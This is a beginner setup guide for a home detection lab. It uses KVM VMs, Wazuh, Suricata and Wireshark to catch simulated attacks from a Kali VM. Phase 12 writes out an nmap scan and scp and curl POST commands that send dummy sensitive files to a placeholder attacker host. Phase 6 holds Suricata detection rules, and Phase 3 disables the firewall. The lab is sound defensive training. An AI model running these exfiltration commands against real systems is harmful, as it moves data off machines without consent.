# 📖 Setup Guide — ShadowSOC Lab

Complete beginner-friendly setup from scratch.

---

## Prerequisites

| Requirement | Minimum |
|---|---|
| Host RAM | 12 GB (Ubuntu Desktop needs 6 GB alone) |
| Host Storage | 100 GB free |
| Host OS | Fedora Linux (or any Linux with KVM) |
| Internet | Required for AWS Wazuh connectivity |

---

## Phase 1 — Fedora Host Setup

```bash
# Install KVM virtualization
sudo dnf install @virtualization
sudo systemctl enable --now libvirtd
sudo usermod -aG libvirt $USER
# REBOOT — logging out is not enough
```

---

## Phase 2 — Create Virtual Machines

Use **Virtual Machine Manager** (virt-manager).

### Kali Linux

| Setting | Value |
|---|---|
| RAM | 3 GB |
| CPU | 2 cores |
| Storage | 30 GB |
| Network | default (virbr0 NAT) |

### Ubuntu Desktop

| Setting | Value |
|---|---|
| RAM | 6 GB |
| CPU | 4 cores |
| Storage | 50 GB |
| Network | default (virbr0 NAT) |

> Use the default KVM NAT network for both. Do not create custom subnets.

---

## Phase 3 — Verify Network Connectivity

```bash
# Find IPs
ip a   # on each VM

# Test from Kali
ping <UBUNTU-IP>

# If ping fails on Ubuntu
sudo ufw disable
```

---

## Phase 4 — Install Wazuh Agent on Ubuntu Desktop

```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Download correct .deb package (must match manager version — check first)
# sudo /var/ossec/bin/wazuh-control info  ← run on manager to get version
wget https://packages.wazuh.com/4.x/apt/pool/main/w/wazuh-agent/wazuh-agent_4.7.5-1_amd64.deb

# Install with manager IP
sudo WAZUH_MANAGER='<AWS_WAZUH_IP>' WAZUH_AGENT_NAME='Ubuntu-Agent' dpkg -i ./wazuh-agent_4.7.5-1_amd64.deb

# Start agent
sudo systemctl daemon-reload
sudo systemctl enable wazuh-agent
sudo systemctl start wazuh-agent

# Verify
sudo systemctl status wazuh-agent
```

---

## Phase 5 — Install Suricata

```bash
sudo apt install suricata -y
sudo systemctl enable suricata
sudo systemctl start suricata
sudo systemctl status suricata
```

---

## Phase 6 — Add Custom Suricata Rules

```bash
sudo nano /etc/suricata/rules/local.rules
```

Paste:
```
alert icmp any any -> any any (msg:"ICMP Ping Detected"; sid:1000001; rev:1;)
alert http any any -> any any (msg:"Possible Data Exfiltration"; flow:to_server,established; content:"POST"; http_method; sid:100001; rev:1;)
alert tcp any any -> any 22 (msg:"SSH Connection Detected"; sid:1000005; rev:1;)
```

Save (CTRL+O, CTRL+X), then:
```bash
sudo systemctl restart suricata
```

---

## Phase 7 — Integrate Suricata with Wazuh

```bash
sudo nano /var/ossec/etc/ossec.conf
```

Add inside `<ossec_config>`:
```xml
<localfile>
  <log_format>json</log_format>
  <location>/var/log/suricata/eve.json</location>
</localfile>
```

```bash
sudo systemctl restart wazuh-agent
```

---

## Phase 8 — Install OpenSSH on Victim (Ubuntu)

```bash
sudo apt install openssh-server -y
sudo systemctl enable ssh
sudo systemctl start ssh
```

---

## Phase 9 — Install OpenSSH on Kali (to receive SCP files)

```bash
sudo apt install openssh-server -y
sudo systemctl enable ssh
sudo systemctl start ssh
```

---

## Phase 10 — Install Wireshark

```bash
sudo apt install wireshark -y
# When asked: select YES for non-root capture
sudo usermod -aG wireshark $USER
sudo reboot
```

After reboot:
```bash
groups  # should include "wireshark"
wireshark  # should show network interfaces
```

---

## Phase 11 — Create Sensitive Test Files

```bash
mkdir ~/sensitive_data
echo "Confidential Company Data" > ~/sensitive_data/company.txt
echo "Employee Salaries" > ~/sensitive_data/salaries.txt
echo "Customer Database" > ~/sensitive_data/customers.txt
```

---

## Phase 12 — Run Attack Simulations

### Start packet capture first:
```bash
sudo tcpdump -i any -w exfiltration.pcap
```

### Then in separate terminal — run attacks:

```bash
# From Kali: Nmap scan
nmap -sV <UBUNTU-IP>

# From Ubuntu: SCP exfiltration
scp ~/sensitive_data/company.txt kali@<KALI-IP>:/home/kali/

# From Kali: Start HTTP server
python3 -m http.server 8080

# From Ubuntu: HTTP POST exfiltration
cd ~/sensitive_data
curl -X POST -F "file=@company.txt" http://<KALI-IP>:8080
```

### Stop capture:
```bash
# CTRL + C in tcpdump terminal
```

---

## Phase 13 — Analyze Results

```bash
# View Suricata alerts
sudo tail -f /var/log/suricata/fast.log

# Open PCAP
wireshark exfiltration.pcap

# Check Wazuh dashboard
https://<AWS-WAZUH-IP>
```
